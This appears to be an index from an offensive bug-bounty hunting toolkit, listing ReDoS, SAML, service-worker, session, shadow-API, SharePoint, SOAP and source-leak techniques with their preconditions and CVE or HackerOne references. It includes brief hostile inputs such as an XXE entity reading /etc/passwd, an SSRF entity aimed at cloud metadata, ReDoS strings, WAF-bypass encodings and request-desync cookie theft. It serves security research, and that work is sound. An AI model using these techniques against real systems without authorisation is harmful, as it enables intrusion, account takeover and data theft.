| REXML Hash.from_xml attribute repeated > | any XML-accepting controller | hunt-redos.md → Disclosed Report Citations | H1 #2645836 |
| REXML nested elements attribute O(n²) | '<D>'*2000 | hunt-redos.md → Disclosed Report Citations | H1 #3002543, CVE-2024-43398 |
| Ruby date gem Date.parse | untrusted date input; fix=128-byte limit | hunt-redos.md → Disclosed Report Citations | H1 #1404789, CVE-2021-41817 |
| CGI::Cookie.parse crafted cookie | super-linear cookie strings | hunt-redos.md → Disclosed Report Citations | H1 #3013913 |
| WEBrick DigestAuth split_param_value | Authorization: Digest a="\b\b\b..." | hunt-redos.md → Disclosed Report Citations | H1 #661722 |
| undici headerValueNormalize | Headers.set/append; tab repeat | hunt-redos.md → Disclosed Report Citations | H1 #1784449 |
| is-my-json-valid email regex | any endpoint validating email format | hunt-redos.md → Disclosed Report Citations | H1 #317548 |
| Fastify ajv allErrors slow-validation | maxLength/maxItems-guarded schemas still slow | hunt-redos.md → Disclosed Report Citations | H1 #903521 |
| subscriptions-transport-ws CVE-2021-32640 | pinned dependency; header parser | hunt-redos.md → Disclosed Report Citations | H1 #1538157, CVE-2021-32640 |
| GitLab Gfm uploads_rewriter scan | '![l'*100000 issue description move | hunt-redos.md → Disclosed Report Citations | H1 #1543584 |
| nested-paren parse hang | /api/skin/search?name= (((((() | hunt-redos.md → Disclosed Report Citations | H1 #993582 |
| WAF payload encoding differential | WAF filters a+-style; double URL-encode / Unicode lookalikes | hunt-redos.md → Bypass Techniques | - |
| Rate-limit spread across XFF | rate limit on endpoint | hunt-redos.md → Bypass Techniques | - |
| RE2-in-other-layer test | backend Go/RE2 but Ruby/PHP/JS/Java PCRE2 elsewhere | hunt-redos.md → Bypass Techniques | - |
| Cache-miss force | regex only on cache miss; cache-buster params | hunt-redos.md → Bypass Techniques | - |

---

## SAML

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| XSW1–XSW8 signature wrapping | signed assertion present; forged duplicate in Extensions/Advice/ds:Object/SubjectConfirmationData | hunt-saml.md → Payload & Detection Patterns | H1 #356284, H1 #2682551, CVE-2024-45409 |
| Signature stripping / fail-open | signed flag defaults false; empty IdP cert field | hunt-saml.md → Crown Jewel Targets | CVE-2023-37471, CVE-2026-46423 |
| Document KeyInfo trust | SP trusts embedded KeyInfo not static key selector | hunt-saml.md → Bypass Techniques | CVE-2023-48703 |
| NameID comment truncation | canonicalization strips comments pre-sign; DOM returns truncated | hunt-saml.md → Real Impact Examples | CVE-2017-11427, CVE-2018-7340 |
| Void Canonicalization Golden SAML | relative xmlns URI → libxml2 c14n error → empty digest | hunt-saml.md → Bypass Techniques | CVE-2025-25291, CVE-2025-25292 |
| Attribute pollution ID/samlp:ID | order-dependent xmlGetProp/getNamedItem winner | hunt-saml.md → Bypass Techniques | CVE-2025-23369 |
| REXML xml:xmlns reserved-prefix | hide Signature from //ds:Signature XPath | hunt-saml.md → Bypass Techniques | - |
| Audience/Recipient cross-SP replay | minted for SP-A replayed at SP-B; Conditions stripped | hunt-saml.md → Gate 0 Validation | CVE-2022-23600, H1 #888930 |
| IdP-initiated unsolicited flow | no InResponseTo; ACS accepts fresh assertion | hunt-saml.md → Bypass Techniques | CVE-2026-49284 |
| Admin role AttributeStatement injection | JIT provisioning maps role to provisioned admin | hunt-saml.md → Crown Jewel Targets | - |
| Document-wide DigestValue XPath | //ds:DigestValue not scoped to SignedInfo; forge into Extensions | hunt-saml.md → Real Impact Examples | H1 #2682551, CVE-2024-45409 |
| Encrypted-assertions XSW | signature over duplicated decrypted doc; signed node consumed | hunt-saml.md → Real Impact Examples | H1 #2579939, CVE-2024-4985, CVE-2024-9487 |
| AuthnStatement 2FA bypass | forged AuthnStatement outside signed Assertion | hunt-saml.md → Disclosed Report Citations | H1 #2851261, CVE-2024-12093 |
| HTTP-Redirect binding confusion | unsigned message accepted | hunt-saml.md → Disclosed Report Citations | CVE-2025-27773 |
| libxml2 signature bypass SimpleSAMLphp | fabricated response accepted | hunt-saml.md → Disclosed Report Citations | CVE-2025-66475 |
| NotOnOrAfter SubjectConfirmationData | replay-window widening | hunt-saml.md → Disclosed Report Citations | CVE-2026-1190 |
| Signed federation metadata as seed | Azure AD/Okta public metadata; metadata?sign=true | hunt-saml.md → Attack Surface Signals | CVE-2024-45409, CVE-2025-25291 |
| Signed IdP error response seed | malformed AuthnRequest → signed error carries void-c14n | hunt-saml.md → Payload & Detection Patterns | - |
| crewjam/saml multiple Assertion XSW | duplicate Assertion elements bypass validation | hunt-saml.md → Disclosed Report Citations | CVE-2022-41912 |
| crewjam/saml unsigned-appears-signed | XML round-trip bypass | hunt-saml.md → Disclosed Report Citations | CVE-2020-27846 |
| Email domain control-char bypass | trailing control chars on SAML signup email | hunt-saml.md → Disclosed Report Citations | H1 #2101076 |

---

## Service Worker

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| XSS → SW registration persistence | any same-origin XSS; register attacker-served JS with scope '/' | hunt-service-worker.md → Crown Jewel Targets | CVE-2024-42009 |
| SW-XSS register search-param hijack | register() URL search params read into importScripts/eval | hunt-service-worker.md → Bypass Techniques | - |
| importScripts attacker host | worker reads location.search host → importScripts | hunt-service-worker.md → Payload & Detection Patterns | - |
| Service-Worker-Allowed scope takeover | header on attacker-writable path; uploads dir | hunt-service-worker.md → Payload & Detection Patterns | - |
| Cache API page-context poisoning | same-origin script caches.open().put on HTML/JS | hunt-service-worker.md → Payload & Detection Patterns | - |
| POST body credential capture | fetch handler clones POST bodies on login | hunt-service-worker.md → Real Impact Examples | CVE-2024-42009 |
| OAuth code interception via SW | Pages site SW intercepts /auth callback | hunt-service-worker.md → Real Impact Examples | H1 #1439552, CVE-2022-1148 |
| CSRF token leak in SW file | per-session SW embeds rt token | hunt-service-worker.md → Real Impact Examples | H1 #127703 |
| SW-cache timing side channel | measure time-to-cache for private endpoints | hunt-service-worker.md → Real Impact Examples | H1 #350739 |
| Pages API-token auth param gap | malicious link steals API token | hunt-service-worker.md → Disclosed Report Citations | H1 #718460, CVE-2021-22171 |
| Angular SW redirect policy strip | request reconstruction follows 3xx | hunt-service-worker.md → Disclosed Report Citations | CVE-2026-50169 |
| Angular SW credentials omit strip | session leak / post-logout cache retention | hunt-service-worker.md → Disclosed Report Citations | CVE-2026-50184 |
| CSP worker-src path-not-search bypass | path-only CSP; search-param SW-XSS | hunt-service-worker.md → Bypass Techniques | - |
| JSONP as SW scriptURL | unfiltered callback param | hunt-service-worker.md → Bypass Techniques | - |
| DOM clobbering getElementById | element injection controls register/importScripts value | hunt-service-worker.md → Bypass Techniques | - |
| Stale-worker outlive patch | avg ~40 days; 24h SW script cache | hunt-service-worker.md → Bypass Techniques | - |
| postMessage origin gate missing | message handler lacks event.origin/source | hunt-service-worker.md → Common Root Causes | - |
| Push subscription hijack | attacker-influenced applicationServerKey | hunt-service-worker.md → Common Root Causes | - |
| Chrome SW UAF sandbox escape | ServiceWorker use-after-free | hunt-service-worker.md → Disclosed Report Citations | CVE-2026-7922 |
| Chrome SW SOP bypass | insufficient policy enforcement | hunt-service-worker.md → Disclosed Report Citations | CVE-2026-9115 |
| Firefox SW UAF family | BeginReading / actor destruction / nested sync loop | hunt-service-worker.md → Disclosed Report Citations | CVE-2016-2811, CVE-2016-5259, CVE-2016-5287 |
| Firefox SWManager race buffer overflow | get() race | hunt-service-worker.md → Disclosed Report Citations | CVE-2016-2812 |

---

## Session

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Session fixation URL-param | ?SESSIONID accepted; no rotation at privilege upgrade | hunt-session.md → Payload & Detection Patterns | H1 #1181962, CVE-2023-40273 |
| Soft-rotation dual-session | new SID issued but old remains valid | hunt-session.md → Bypass Techniques | - |
| Logout no server-side destroy | old cookie still hits authed endpoints | hunt-session.md → Disclosed Report Citations | H1 #288 |
| Password change no invalidation | concurrent sessions survive rotation | hunt-session.md → Disclosed Report Citations | H1 #1118402, H1 #2295098 |
| MFA-pending session survives password change | partial-auth state kept | hunt-session.md → Disclosed Report Citations | H1 #743518 |
| Predictable session token issuance | same token returned pre-valid | hunt-session.md → Disclosed Report Citations | H1 #1245762 |
| Sequential/small SID brute | 32768 values; rand(); base64(user_id) | hunt-session.md → Common Root Causes | CVE-2024-47945, CVE-2026-2439 |
| Missing HttpOnly on session | XSS reads cookie | hunt-session.md → Disclosed Report Citations | H1 #7033 |
| Missing Secure on session | plaintext HTTP capture | hunt-session.md → Disclosed Report Citations | H1 #224379 |
| Domain= subdomain tossing | broad Domain= on auth cookie | hunt-session.md → Bypass Techniques | H1 #423136 |
| Cookie sandwich HttpOnly fold | $Version RFC2109; reflected tracking JSON | hunt-session.md → Payload & Detection Patterns | PortSwigger Fedotkin |
| __Host-/__Secure- prefix bypass | whitespace-prefixed name / $Version legacy | hunt-session.md → Bypass Techniques | - |
| SameSite Lax top-level GET | state-changing GET reachable; 2-min Lax window | hunt-session.md → Bypass Techniques | - |
| Cross-context session reuse | web-UI SID accepted on XML-RPC admin API | hunt-session.md → Disclosed Report Citations | H1 #3672641, CVE-2026-34917 |
| Session misbinding destroy | destroy endpoint trusts payload not session owner | hunt-session.md → Disclosed Report Citations | H1 #3154983 |
| Smuggling → cookie theft | CL.TE desync + open redirect to attacker host | hunt-session.md → Disclosed Report Citations | H1 #737140 |
| Header token smuggling harvest | X-Access-Token in bulk via desync | hunt-session.md → Disclosed Report Citations | H1 #771666 |
| Admin subdomain desync splice | admin host behind proxy | hunt-session.md → Disclosed Report Citations | H1 #740037 |
| Privileged session cookie replay | leaked analyst cookie; no IP/device bind | hunt-session.md → Real Impact Examples | H1 #745324 |
| Role cached at login | demotion/bot conversion keeps old perms | hunt-session.md → Real Impact Examples | CVE-2025-1412 |
| AEAD implicit tag length | openssl_decrypt truncated tag; 1-byte brute | hunt-session.md → Step-by-Step Hunting Methodology | sideni.xyz OpenSSL |
| AEAD bit-flip admin forge | GCM/ChaCha20 stream-cipher XOR | hunt-session.md → Bypass Techniques | - |
| Nonce-reuse GHASH key recovery | empty ct + original nonce → offline tags | hunt-session.md → Bypass Techniques | - |
| Format-validity oracle decrypt | JSON/XML/gzip parse success separate from tag | hunt-session.md → Step-by-Step Hunting Methodology | - |
| Token in URL / Referer leak | SID rewriting; query/fragment tokens | hunt-session.md → Payload & Detection Patterns | - |
| CORS reflected origin + credentials | session endpoint reflects attacker Origin | hunt-session.md → Payload & Detection Patterns | - |
| JWT-as-session ghost | long exp, no jti denylist, post-logout still valid | hunt-session.md → Step-by-Step Hunting Methodology | - |

---

## Shadow API

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Versioned path still live | /v1/ /v2/ returns non-404; behavioral delta vs current | hunt-shadow-api.md → Step-by-Step Hunting Methodology | - |
| Header versioning regression | Accept vnd / X-API-Version; old version weaker auth/rate-limit | hunt-shadow-api.md → Step-by-Step Hunting Methodology | - |
| Archived/wayback spec diff | second OpenAPI resolves; comm -23 v1-only paths still live | hunt-shadow-api.md → Step-by-Step Hunting Methodology | - |
| Expired/low-priv token on old version | old accepts what current rejects | hunt-shadow-api.md → Bypass Techniques | - |
| Rate-limit regression old version | missing 429 on old, present on current | hunt-shadow-api.md → Step-by-Step Hunting Methodology | - |
| Non-prod endpoint audit bypass | --endpoint-url; CloudTrail events=0 vs prod | hunt-shadow-api.md → Real Impact Examples | H1 #2800091 |
| AWS ssm non-prod unlogged | DescribeInstanceProperties no CloudTrail | hunt-shadow-api.md → Disclosed Report Citations | H1 #2926361 |
| AWS datazone non-prod unlogged | list-domains --endpoint-url | hunt-shadow-api.md → Disclosed Report Citations | H1 #2981210 |
| AWS s3tables non-prod people.aws.dev | internal NLB; admin-vs-noperm differential | hunt-shadow-api.md → Disclosed Report Citations | H1 #3780277 |
| CT-monitor fresh non-prod endpoints | AccessDeniedException names IAM action = real endpoint | hunt-shadow-api.md → Bypass Techniques | H1 #3014785 |
| bedrock-mantle parallel plane | same ABSK on undocumented OpenAI-compatible base URL | hunt-shadow-api.md → Real Impact Examples | H1 #3702072 |
| SCP Deny bypass via IAM prefix | bedrock-mantle:* not bedrock:* | hunt-shadow-api.md → Real Impact Examples | H1 #3702072 |
| CloudTrail JSON path miss | bearer flag at requestParameters not additionalEventData | hunt-shadow-api.md → Real Impact Examples | H1 #3702072 |
| Internal GraphQL weaker checks | /admin/internal/web/graphql/* fileCopy no store authz | hunt-shadow-api.md → Real Impact Examples | H1 #981472 |
| Legacy metadata privacy bypass | oembed ignores video privacy | hunt-shadow-api.md → Real Impact Examples | H1 #111386 |
| cron.yaml internal route unauth | /internal/cron/* no authz | hunt-shadow-api.md → Disclosed Report Citations | H1 #1066790 |
| Deprecated owners.query policy skip | returns metadata for objects caller cannot read | hunt-shadow-api.md → Disclosed Report Citations | H1 #1584409 |
| Version header fall-through | bogus X-API-Version routes to oldest | hunt-shadow-api.md → Bypass Techniques | - |
| Path no-version fallback | /api/ routes to first registered version | hunt-shadow-api.md → Bypass Techniques | - |
| Media-type fallback | bare JSON vs vnd media-type hits different handlers | hunt-shadow-api.md → Bypass Techniques | - |
| Introspection on internal GraphQL | IntrospectionQuery maps hidden mutations | hunt-shadow-api.md → Bypass Techniques | - |

---

## SharePoint

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| ToolShell unauth RCE chain | anonymous ToolPane.aspx 200 + anonymous FormDigest | hunt-sharepoint.md → Real Impact Examples | CVE-2025-53770, CVE-2025-53771 |
| FormDigest bypass SignOut Referer | ToolPane POST with Referer SignOut.aspx | hunt-sharepoint.md → Bypass Techniques | CVE-2025-49706 |
| Anonymous contextinfo FormDigest | POST /_api/contextinfo mints token without session | hunt-sharepoint.md → Attack Surface Signals | - |
| Anonymous SOAP web services | /_vti_bin/*.asmx?WSDL 200 pre-auth | hunt-sharepoint.md → Real Impact Examples | H1 #807915, H1 #920403, H1 #300539 |
| Picker.aspx type-existence oracle | PickerDialogType assembly-qualified probe | hunt-sharepoint.md → Step-by-Step Hunting Methodology | H1 #534630, CVE-2019-0604 |
| SafeControl control-injection RCE | type oracle + version disclosure pairs payload | hunt-sharepoint.md → Crown Jewel Targets | CVE-2019-0604, CVE-2020-1181 |
| NTLM Type-2 AD topology disclosure | anonymous 401 NTLM challenge decode TargetInfo | hunt-sharepoint.md → Real Impact Examples | H1 #853284 |
| NTLM → EternalBlue chain | Type-2 leak + exposed SMB host | hunt-sharepoint.md → Real Impact Examples | H1 #853284 |
| _vti_inf.html FPVersion disclosure | FrontPage config reveals exact build | hunt-sharepoint.md → Real Impact Examples | H1 #2180018, H1 #761617 |
| Authentication.asmx Login sink | Forms-auth zone; no UI lockout | hunt-sharepoint.md → Crown Jewel Targets | - |
| EoL farm permanent CVE window | SP 2013/2016/2019 no ESU | hunt-sharepoint.md → Common Root Causes | CVE-2026-58644, CVE-2026-55040 |
| customErrors Off stack leak | /_layouts/15/error.aspx full traces | hunt-sharepoint.md → Common Root Causes | - |
| EoL-day deserialization CVEs | published on exact SP2016/2019 EoL date | hunt-sharepoint.md → Disclosed Report Citations | CVE-2026-58644, CVE-2026-45659, CVE-2026-56164 |
| Azure JWT access token spoofing | JWT EoP on SharePoint | hunt-sharepoint.md → Disclosed Report Citations | CVE-2023-29357 |
| Path traversal RCE | 2024 SP path traversal | hunt-sharepoint.md → Disclosed Report Citations | CVE-2024-38094, CVE-2024-38024 |
| 2019 RCE cluster | unsafe WebControls / Picker.aspx campaign | hunt-sharepoint.md → Disclosed Report Citations | CVE-2019-0594, CVE-2019-1257 |
| CSRF spoofing SP | 2019 CSRF | hunt-sharepoint.md → Disclosed Report Citations | CVE-2019-1259 |

---

## SOAP

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| SOAP body XXE file read | DOCTYPE in envelope; file:///etc/passwd entity | hunt-soap.md → Real Impact Examples | H1 #762251 |
| Blind XXE OOB callback | external parameter entity to attacker DTD | hunt-soap.md → Step-by-Step Hunting Methodology | H1 #36450 |
| XXE → cloud metadata SSRF | entity SYSTEM http://169.254.169.254 | hunt-soap.md → Payload & Detection Patterns | - |
| WSDL-fetch XXE | PHP SoapClient / wsdlimport pulls caller WSDL | hunt-soap.md → Bypass Techniques | CVE-2013-1824, CVE-2026-65432 |
| SOAPAction spoofing | dispatch on header, authz on body mismatch | hunt-soap.md → Real Impact Examples | CVE-2022-38712, CVE-2012-3451 |
| HNAP SOAPAction command injection | SOAPAction mixed into system() | hunt-soap.md → Common Root Causes | CVE-2015-2051, CVE-2019-10891 |
| XML bomb billion laughs | nested entities no expansion limits | hunt-soap.md → Payload & Detection Patterns | CVE-2003-1564, CVE-2024-1455 |
| WS-Security replay | signed envelope re-POSTed; no ReplayCache | hunt-soap.md → Gate 0 Validation | CVE-2026-41000, CVE-2026-54783 |
| WebLogic wls-wsat XMLDecoder | WorkContext header deserialization | hunt-soap.md → Real Impact Examples | CVE-2017-10271, H1 #810755 |
| .NET SOAP-moniker CRLF code injection | WSDL address CRLF → csc compile | hunt-soap.md → Real Impact Examples | CVE-2017-8759 |
| SOAPwn file:// proxy write | SoapHttpClientProtocol Url attacker-controlled | hunt-soap.md → .NET HTTP Client Proxy Hijack & WSDL-Import RCE (SOAPwn — watchTowr Labs, BH Europe) | CVE-2025-34392 |
| SOAPwn preauth RCE Barracuda | InvokeRemoteMethod urlwsdl → webshell | hunt-soap.md → Real Impact Examples | CVE-2025-34392 |
| SOAPwn Ivanti EPM | WSDL import file write | hunt-soap.md → Disclosed Report Citations | CVE-2025-13659 |
| ServiceDescriptionImporter no scheme check | soap12:address location=file:// lands as base.Url | hunt-soap.md → .NET HTTP Client Proxy Hijack & WSDL-Import RCE (SOAPwn — watchTowr Labs, BH Europe) | - |
| Namespace-carrier payload no-arg | WSDL namespace in every SOAP body | hunt-soap.md → .NET HTTP Client Proxy Hijack & WSDL-Import RCE (SOAPwn — watchTowr Labs, BH Europe) | - |
| SOAP SQL execution DBA | SOAP admin panel reaches SQL | hunt-soap.md → Real Impact Examples | CVE-2018-16803, H1 #390359 |
| SharePoint asmx anonymous SOAP | /_vti_bin exposed | hunt-soap.md → Disclosed Report Citations | H1 #920401, H1 #761158 |
| PHP SoapClient type confusion | SoapClient memory leak / code exec | hunt-soap.md → Disclosed Report Citations | H1 #73245, H1 #116773 |
| HNAP PrivateLogin auth bypass | crafted XML elements | hunt-soap.md → Disclosed Report Citations | CVE-2020-8863, CVE-2020-8864 |
| XPath injection SOAP backend | predicate 1=1 auth bypass | hunt-soap.md → Disclosed Report Citations | CVE-2019-0370 |
| Apache SOAP RPCRouterServlet XXE | file read via SOAP RPC | hunt-soap.md → Disclosed Report Citations | CVE-2022-40705 |
| CXF WS-Transfer XXE | insecure default WS-Transfer | hunt-soap.md → Disclosed Report Citations | CVE-2026-44618 |

## Source Leak

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Array-param PHP FPD | param[]=x into trim()/strlen(); array-given warning + path | hunt-source-leak.md → Payload & Detection Patterns → FPD trigger payloads (batch-test every form endpoint) | H1 #7903, #8088, #8090, #8091, #9256, #9745 |
| Malformed-cookie FPD | invalid session cookie value; session_start()/json decode warning + path | hunt-source-leak.md → Disclosed Report Citations → Malformed-cookie / session FPD | H1 #4931, #7736, #708076, #230098 |
| CSRF-mutation FPD | blank/removed CSRF token; validation exception + path | hunt-source-leak.md → Disclosed Report Citations → CSRF-mutation / token-replay FPD | H1 #148890, #150018 |
| Nonexistent-file lock FPD | loadfile/savefile on missing filename; "Could not obtain lock" + abs path | hunt-source-leak.md → Disclosed Report Citations → Nonexistent-file / upload / asset-ENOENT FPD | H1 #85201, #87505, #919429 |
| Undecodable-URL FPD | GET /%ff/; encodings module path in error | hunt-source-leak.md → Disclosed Report Citations → Undefined-index / error-forcing FPD | H1 #138659 |
| Malformed-serialize FPD | unserialize notice on crafted review[phraseObject]; path + SQL stack | hunt-source-leak.md → Payload & Detection Patterns → FPD trigger payloads (batch-test every form endpoint) | H1 #7972 |
| Dead-backend stack trace | force dead MySQL backend; full Ruby stack + /artifacts layout | hunt-source-leak.md → Disclosed Report Citations → Dead-backend / race-triggered FPD | H1 #157876 |
| Race-triggered FPD | concurrent registration; OptimisticVerificationException leaks Windows build path + SQL | hunt-source-leak.md → Disclosed Report Citations → Dead-backend / race-triggered FPD | H1 #2213381 |
| Plugin direct-hit FPD | fetch wp-content/plugins/<plugin>/*.php; direct-hit PHP notice + webroot | hunt-source-leak.md → Disclosed Report Citations → Plugin / bundle direct-hit FPD | H1 #6362, #9485, #503804, #591002, #153628 |
| Path-disclosure JSON field | profile/user API returns storageLocation-style path-typed field | hunt-source-leak.md → Payload & Detection Patterns → Path-disclosure JSON-field signals | H1 #1690510, #1246721 |
| X-Sendfile path leak | response header x-sendfile/x-accel-redirect discloses sandbox path | hunt-source-leak.md → Disclosed Report Citations → Header / API-field path leaks | H1 #26825 |
| Differential path oracle | move-file wrong vs correct path; error text differs (existence oracle) | hunt-source-leak.md → Disclosed Report Citations → Header / API-field path leaks | H1 #174645 |
| DELETE-method FPD | DELETE replay; serialized \u0000*\u0000file = abs script paths | hunt-source-leak.md → Disclosed Report Citations → Header / API-field path leaks | H1 #1354334 |
| Express JSON stack | bare GET /auth/login; absolute deploy paths in "stack" field | hunt-source-leak.md → Payload & Detection Patterns → Error-message / stack-trace disclosure payloads | H1 #128853, #129712, #133375 |
| Django DEBUG traceback | nonexistent path; DEBUG=True traceback + settings + endpoint list | hunt-source-leak.md → Payload & Detection Patterns → Error-message / stack-trace disclosure payloads | H1 #1434276, #2201370 |
| Sinatra show_exceptions | invalid oauth_redirect_uri cookie; env/config/source dump | hunt-source-leak.md → Payload & Detection Patterns → Error-message / stack-trace disclosure payloads | H1 #315205 |
| Laravel Ignition RCE | /_ignition/execute-solution; php-filter log poisoning | hunt-source-leak.md → Disclosed Report Citations → Error-message / debug-mode disclosure | CVE-2021-3129, H1 #2765259 |
| Verbose SQL error FPD | lone ' in numeric/order field; MySQL version + full INSERT leak | hunt-source-leak.md → Payload & Detection Patterns → Error-message / stack-trace disclosure payloads | H1 #3403450 |
| Hidden debug-mode param | rdShowModes= / aam-media=1 unmask hidden content even with debug off | hunt-source-leak.md → Disclosed Report Citations → Error-message / debug-mode disclosure | H1 #200079, #1106505, #1106009 |
| App error log PII | ORDER_ERROR_LOG records full INSERT with customer PII; grep logs | hunt-source-leak.md → Disclosed Report Citations → Error-message / debug-mode disclosure | H1 #3242830 |
| CORS reflect-any-origin + credentials | reflect Origin + Access-Control-Allow-Credentials; cross-origin JSON read | hunt-source-leak.md → Payload & Detection Patterns → Cross-origin disclosure payloads | H1 #235200, #1183601, #2450685 |
| JSONP privacy bypass | ?callback= path skips auth/privacy check | hunt-source-leak.md → Disclosed Report Citations → Cross-origin / client-side disclosure | H1 #361951 |
| Referer token leak | secrets in URL leak via Referer on outbound click | hunt-source-leak.md → Disclosed Report Citations → Cross-origin / client-side disclosure | H1 #738 |
| OAuth redirect_uri subdomain open | return_to/redirect_uri accepts any *.(myshopify\|shopify).com | hunt-source-leak.md → Disclosed Report Citations → Cross-origin / client-side disclosure | H1 #151058 |
| Back-forward cache PII | no Cache-Control: no-store; press Back after logout re-shows PII | hunt-source-leak.md → Disclosed Report Citations → Cross-origin / client-side disclosure | H1 #13939, #2946927 |
| WS frame PII broadcast | websocket frames push emails/tokens/hashes to any connected client | hunt-source-leak.md → Payload & Detection Patterns → Stack-trace / PII detection regex | H1 #163464, #163467, #168223 |
| External-URL media fetch beacon | message externalMedia.media.url OOB; victim device metadata on open | hunt-source-leak.md → Disclosed Report Citations → Cross-origin / client-side disclosure | H1 #1801427 |
| Deep-link host-check bypass | exported deep-link router loads attacker URL in WebView; token exfil | hunt-source-leak.md → Disclosed Report Citations → Cross-origin / client-side disclosure | H1 #532225 |
| Phabricator F-code object ref | {F<id>} in comment; private files render with no ACL | hunt-source-leak.md → Disclosed Report Citations → IDOR / object-reference / token-substitution PII reads | H1 #221950 |
| Sequential/base64 IDOR | base64({year}{id}) decode/increment; walk numeric download IDs | hunt-source-leak.md → Payload & Detection Patterns → Object-reference / enumerable-ID disclosure payloads | H1 #49170, #484377, #1626508, #2967032 |
| User-scoped panel username swap | swap username/uid in /u/<name>/notifications or UpdateProfile | hunt-source-leak.md → Payload & Detection Patterns → Object-reference / enumerable-ID disclosure payloads | H1 #268224, #2586584 |
| Client-set cookie identity | swap UID2-style cookie; server honors client-set value | hunt-source-leak.md → Disclosed Report Citations → IDOR / object-reference / token-substitution PII reads | H1 #1004745 |
| Unauth /users listing | unauth user listing returns id/name/email/role/auth_data | hunt-source-leak.md → Disclosed Report Citations → Unauthenticated PII data endpoints & user enumeration | H1 #3027405, #1218461, #197786 |
| WP REST users listing | /wp-json/wp/v2/users/ unauth admin account listing | hunt-source-leak.md → Disclosed Report Citations → Unauthenticated PII data endpoints & user enumeration | H1 #197786, #1188998, #2450685 |
| ?format=json site dump | ?format=json enumerates admin accounts for /config login | hunt-source-leak.md → Disclosed Report Citations → Unauthenticated PII data endpoints & user enumeration | H1 #155578 |
| Reset-enumeration oracle | distinct "not found" error confirms account existence | hunt-source-leak.md → Disclosed Report Citations → Unauthenticated PII data endpoints & user enumeration | H1 #91343, #2748003 |
| Private-project existence oracle | toggle_star.json differential 404 content leaks private project | hunt-source-leak.md → Disclosed Report Citations → Unauthenticated PII data endpoints & user enumeration | H1 #605608 |
| Reset email+PIN leak | sequential endpoint returns account email AND numeric reset PIN | hunt-source-leak.md → Disclosed Report Citations → IDOR / object-reference / token-substitution PII reads | H1 #1061736 |
| GraphQL over-fetch email | users query returns email not on public profile (opt-out bypass) | hunt-source-leak.md → Disclosed Report Citations → IDOR / object-reference / token-substitution PII reads | H1 #985124 |
| Attachment URL no-auth | Active Storage attachment/preview URL; direct-URL IDOR unauth | hunt-source-leak.md → Disclosed Report Citations → IDOR / object-reference / token-substitution PII reads | H1 #3467641 |
| Support-ticket stored beacon | unsanitized ticket field = <img> beacon in admin panel | hunt-source-leak.md → Disclosed Report Citations → Stored injection / beacon disclosure of admin data | H1 #634312, #878145 |
| Admin proxy endpoint | public admin.js url=%2F proxy; unauth PII by sequential id | hunt-source-leak.md → Disclosed Report Citations → Stored injection / beacon disclosure of admin data | H1 #1489470 |
| database.php.orig backup | ~/.orig/.bak config copy; plaintext DB creds served | hunt-source-leak.md → Disclosed Report Citations → Config / credential backup files | H1 #1626236, #268888 |
| Atlassian queryconfig dump | unauth /common/queryconfig.action; usernames + passwords + IPs | hunt-source-leak.md → Disclosed Report Citations → Config / credential backup files | H1 #1397788 |
| AEM .1.json selector | .1.json selector serializes webroot templates + system username | hunt-source-leak.md → Disclosed Report Citations → Config / credential backup files | H1 #1939272 |
| .mailmap webroot leak | /.mailmap served from webroot; contributor emails | hunt-source-leak.md → Disclosed Report Citations → Config / credential backup files | H1 #2853023 |
| FrontPage _vti_inf.html | /_vti_inf.html + /_vti_pvt/service.cnf; FPVersion + _vti_bin paths | hunt-source-leak.md → Disclosed Report Citations → Config / credential backup files | H1 #761617, #767066, #2180018 |
| Prow deck /config | Kubernetes Prow deck /config unauth; recon sweep target | hunt-source-leak.md → Disclosed Report Citations → Config / credential backup files | H1 #774872, #775123 |
| S3 ListBucket %0A bypass | %0A path segment past upstream proxy → XML listing + ?marker= | hunt-source-leak.md → Bypass Techniques | H1 #460928 |
| Open S3 bucket dev-backups | open bucket holds sysinfo_* zips; internal logs + admin JWT | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #1121771 |
| Sentry store endpoint | /api/<n>/store GET→POST replay; backend info leak | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #697512 |
| Splunk license-key leak | __raw/services/server/info/server-info; license key | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | CVE-2018-11409, H1 #1860905 |
| LDAP NULL bind | anonymous bind; nmap --script ldap* reads directory | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #1937235 |
| AEM CRXDE unauth | CRXDE Lite/CRX console unauth; repository query reads | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #1095830 |
| Salesforce Aura getItems | getItems on Document/Event/Contact; low-priv sObject read | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #1023572, #1443654, #2294930, #2968391 |
| SAP public info leak | /sap/public/info unauth; internal IP + OS | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #1448218 |
| Public Drive folder PII | public Drive folder linked from .aspx; PII PDFs | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #2926447 |
| Upload-dir PII files | wp-content/uploads/<year>/<month>/ PII PDFs; dork filetype:pdf | hunt-source-leak.md → Disclosed Report Citations → Misconfigured storage / services | H1 #644358, #693933, #1007702, #1050196, #1057269 |
| Indexed reset token | Google indexes password-reset token URLs; cached token = ATO | hunt-source-leak.md → Disclosed Report Citations → Web cache / archive / search-engine PII | H1 #322988 |
| Wayback private content | web.archive.org/web/http://<app>/* retrieves private/invite-only content | hunt-source-leak.md → Disclosed Report Citations → Web cache / archive / search-engine PII | H1 #1070081, #2841436 |
| Confirmation token archivable | email-confirmation token base64 email; Wayback-archived | hunt-source-leak.md → Disclosed Report Citations → Web cache / archive / search-engine PII | H1 #3210022 |
| Google-cache stale PII | cache still serves PII after live patch; cache: dork | hunt-source-leak.md → Disclosed Report Citations → Web cache / archive / search-engine PII | H1 #1074136 |
| Fake-static CSS cache poison | visit fake-static .css URL while authed; anon serves victim PII | hunt-source-leak.md → Disclosed Report Citations → Web cache / archive / search-engine PII | H1 #631589 |
